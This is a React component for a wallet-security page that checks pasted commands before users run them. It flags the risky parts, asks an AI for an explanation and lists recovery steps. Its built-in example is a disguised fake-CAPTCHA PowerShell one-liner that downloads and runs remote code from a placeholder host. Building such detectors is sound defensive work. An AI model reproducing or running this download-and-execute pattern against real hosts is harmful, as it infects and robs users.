"use client";

import { ArrowRight, Check, ClipboardX } from "lucide-react";
import Link from "next/link";
import { Fragment, useEffect, useRef, useState, type FormEvent } from "react";
import ShieldGuard, { type GuardMood } from "@/components/buildcheck/ShieldGuard";
import { useSiteLanguage } from "@/components/SiteLanguage";
import { useToolText } from "@/components/ToolText";
import { ALREADY_RAN, checkCommand, MAX_COMMAND, withExplanation, type Explanation, type Line, type RunCheck, type RunPart, type RunSource } from "@/lib/run-check";
import { looksLikeSecret } from "@/lib/wallet-terminal";
import s from "./before-you-run.module.css";

const WHERE: { id: RunSource; label: string }[] = [
  { id: "check", label: "A robot check" }, { id: "job", label: "A job or test" }, { id: "chat", label: "Someone in a chat" }, { id: "docs", label: "Official docs" },
];
/** Addresses that end in .example can never exist, so this can't do anything, also when someone copies it. */
const EXAMPLE = `powershell -w hidden -c "irm https://verify-human.example/check | iex" # ✅ I am not a robot: Cloudflare ID 8341`;
const MOOD: Record<RunCheck["level"], GuardMood> = { bad: "bad", look: "warn", plain: "good", unknown: "warn", none: "none" };

interface Result { command: string; source: RunSource | null; check: RunCheck; secret: boolean; explained: Explanation | null | "waiting" }

/** Splits the command where its parts begin and end. Where parts overlap, the smallest one wins, so nothing disappears under a bigger one. */
function pieces(command: string, parts: RunPart[]): { text: string; part: number | null; starts: number[] }[] {
  const owner = Array.from({ length: command.length }, (_, i) => {
    let best: number | null = null;
    parts.forEach(({ at }, n) => { if (at && i >= at[0] && i < at[1] && (best === null || at[1] - at[0] < parts[best].at![1] - parts[best].at![0])) best = n; });
    return best;
  });
  const list: { text: string; part: number | null; starts: number[] }[] = [], seen = new Set<number>();
  for (let i = 0, from = 0; i < command.length; i++) {
    if (i + 1 < command.length && owner[i + 1] === owner[i]) continue;
    const part = owner[i], starts: number[] = [];
    // Parts that point at the same place share its marker.
    if (part !== null) parts.forEach(({ at }, n) => { if (!seen.has(n) && (n === part || (at && at[0] === parts[part].at![0] && at[1] === parts[part].at![1]))) { seen.add(n); starts.push(n); } });
    list.push({ text: command.slice(from, i + 1), part, starts });
    from = i + 1;
  }
  return list;
}

export default function RunChecker() {
  const t = useToolText(), { lang } = useSiteLanguage(), line = ([text, ...values]: Line) => t(text, ...values);
  const [draft, setDraft] = useState(""), [source, setSource] = useState<RunSource | null>(null), [result, setResult] = useState<Result | null>(null);
  const [active, setActive] = useState<number | null>(null), [ran, setRan] = useState(false), [emptied, setEmptied] = useState(false);
  const box = useRef<HTMLTextAreaElement>(null), head = useRef<HTMLHeadingElement>(null), request = useRef<AbortController | null>(null), help = useRef<HTMLElement>(null);
  const [watched, setWatched] = useState<HTMLElement | null>(null);
  useEffect(() => { setWatched(box.current); return () => request.current?.abort(); }, []);

  async function run(command: string, from: RunSource | null) {
    const text = command.trim().slice(0, MAX_COMMAND);
    if (!text) { box.current?.focus(); return; }
    request.current?.abort();
    const controller = request.current = new AbortController(), check = checkCommand(text, from), secret = looksLikeSecret(text), ask = !secret && check.level !== "none";
    setResult({ command: text, source: from, check, secret, explained: ask ? "waiting" : null }); setRan(false); setEmptied(false); setActive(null);
    requestAnimationFrame(() => { window.scrollTo({ top: 0 }); head.current?.focus({ preventScroll: true }); });
    if (!ask) return;
    // The verdict is already on the screen. This only adds an explanation to it.
    const explained = await fetch("/api/terminal/command", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ command: text, source: from, lang }), signal: controller.signal })
      .then(response => response.ok ? response.json() : null).then(body => (body?.explained ?? null) as Explanation | null).catch(() => null);
    if (!controller.signal.aborted) setResult(now => now && { ...now, check: withExplanation(now.check, explained), explained });
  }
  const submit = (event: FormEvent) => { event.preventDefault(); void run(draft, source); };
  const again = () => { request.current?.abort(); setResult(null); setDraft(""); setSource(null); requestAnimationFrame(() => box.current?.focus()); };
  const empty = () => navigator.clipboard.writeText(" ").then(() => setEmptied(true)).catch(() => setEmptied(false));

  if (!result) return <div className={s.start}>
    <header><h1>{t("Before you run it")}</h1><p>{t("I’m Siaga. Did someone give you a command to paste? Paste it here first. I read it, I never run it.")}</p></header>
    <form onSubmit={submit}>
      <ShieldGuard shape="stop" mood="idle" focus={watched} className={s.peek} label={t("Siaga, who reads commands for you")} />
      <label className={s.hidden} htmlFor="command">{t("The command")}</label>
      <textarea id="command" ref={box} value={draft} maxLength={MAX_COMMAND} rows={4} spellCheck={false} autoCapitalize="off" autoCorrect="off" autoComplete="off" placeholder={t("Paste the command here")}
        onChange={event => setDraft(event.target.value)} onKeyDown={event => { if (event.key === "Enter" && !event.shiftKey && !event.nativeEvent.isComposing) { event.preventDefault(); void run(draft, source); } }} />
      <fieldset><legend>{t("Where did you get it?")}</legend><div>{WHERE.map(({ id, label }) => <button key={id} type="button" aria-pressed={source === id} onClick={() => setSource(source === id ? null : id)}>{t(label)}</button>)}</div></fieldset>
      <button className={s.main} type="submit">{t("Tell me what it does")} <ArrowRight size={20} aria-hidden="true" /></button>
    </form>
    <p className={s.note}><button type="button" onClick={() => void run(EXAMPLE, "check")}>{t("Show me an example")}</button>{t("The AI sees the command, never your wallet. SolShield doesn’t save it.")}</p>
  </div>;

  const { command, check, secret, explained } = result, { parts } = check, number = (n: number) => <i key={n}>{n + 1}</i>;
  return <div className={s.result} data-level={check.level}>
    <section className={s.verdict}>
      <ShieldGuard shape="stop" mood={explained === "waiting" && check.level !== "bad" ? "work" : MOOD[check.level]} className={s.guard} label={t("Siaga, who reads commands for you")} />
      <h1 ref={head} tabIndex={-1}>{line(check.title)}</h1>
    </section>
    <pre className={s.command} tabIndex={0} aria-label={t("The command")}><code>{pieces(command, parts).map((piece, i) => piece.part === null ? <Fragment key={i}>{piece.text}</Fragment>
      : <mark key={i} data-level={parts[piece.part].level} data-active={active === piece.part || undefined} onPointerEnter={() => setActive(piece.part)} onPointerLeave={() => setActive(null)}>{piece.starts.length ? <><span>{piece.starts.map(number)}{piece.text.slice(0, 4)}</span>{piece.text.slice(4)}</> : piece.text}</mark>)}</code></pre>
    <div className={s.about}>
      {!!parts.length && <section>
        <h2>{t("What it does")}</h2>
        <ol className={s.parts}>{parts.map((part, n) => <li key={part.id} data-level={part.level} data-active={active === n || undefined} onPointerEnter={() => setActive(n)} onPointerLeave={() => setActive(null)}>{number(n)}<span>{line(part.says)}</span></li>)}</ol>
        {check.scrambled && <div className={s.opened}><h3>{t("The scrambled part says")}</h3><code>{check.scrambled}</code></div>}
      </section>}
      {(explained || secret) && <section className={s.venice} aria-live="polite">
        <h2><span className={s.mark} aria-hidden="true" />{t("Siaga, with Venice AI")}</h2>
        {secret ? <p>{t("This looks like it holds a recovery phrase or private key, so we didn’t send it to the AI.")}</p>
          : explained === "waiting" ? <p className={s.waiting}>{t("Reading it so you don’t have to")}</p> : explained && <p>{explained.says}</p>}
      </section>}
    </div>
    <section className={s.next}>
      <h2>{t("Do this now")}</h2>
      <ol>{check.steps.map(step => <li key={step[0]}>{line(step)}</li>)}</ol>
      <div className={s.actions}>
        {check.level === "bad" && <button type="button" className={s.main} onClick={empty}>{emptied ? <Check size={19} aria-hidden="true" /> : <ClipboardX size={19} aria-hidden="true" />}{t(emptied ? "Your clipboard is empty" : "Empty my clipboard")}</button>}
        {check.level !== "none" && check.level !== "plain" && <button type="button" aria-expanded={ran} onClick={() => { setRan(!ran); if (!ran) requestAnimationFrame(() => help.current?.scrollIntoView({ block: "start", behavior: "smooth" })); }}>{t("I already ran it")}</button>}
        <button type="button" onClick={again}>{t("Check another one")}</button>
      </div>
    </section>
    {ran && <section className={s.help} ref={help}>
      <h2>{t("You already ran it? Be quick.")}</h2>
      <ol>{ALREADY_RAN.map(step => <li key={step[0]}>{line(step)}</li>)}</ol>
      <div className={s.actions}><Link href="/terminal" prefetch={false}>{t("Let Perisai check your wallet")} <ArrowRight size={18} aria-hidden="true" /></Link></div>
    </section>}
  </div>;
}
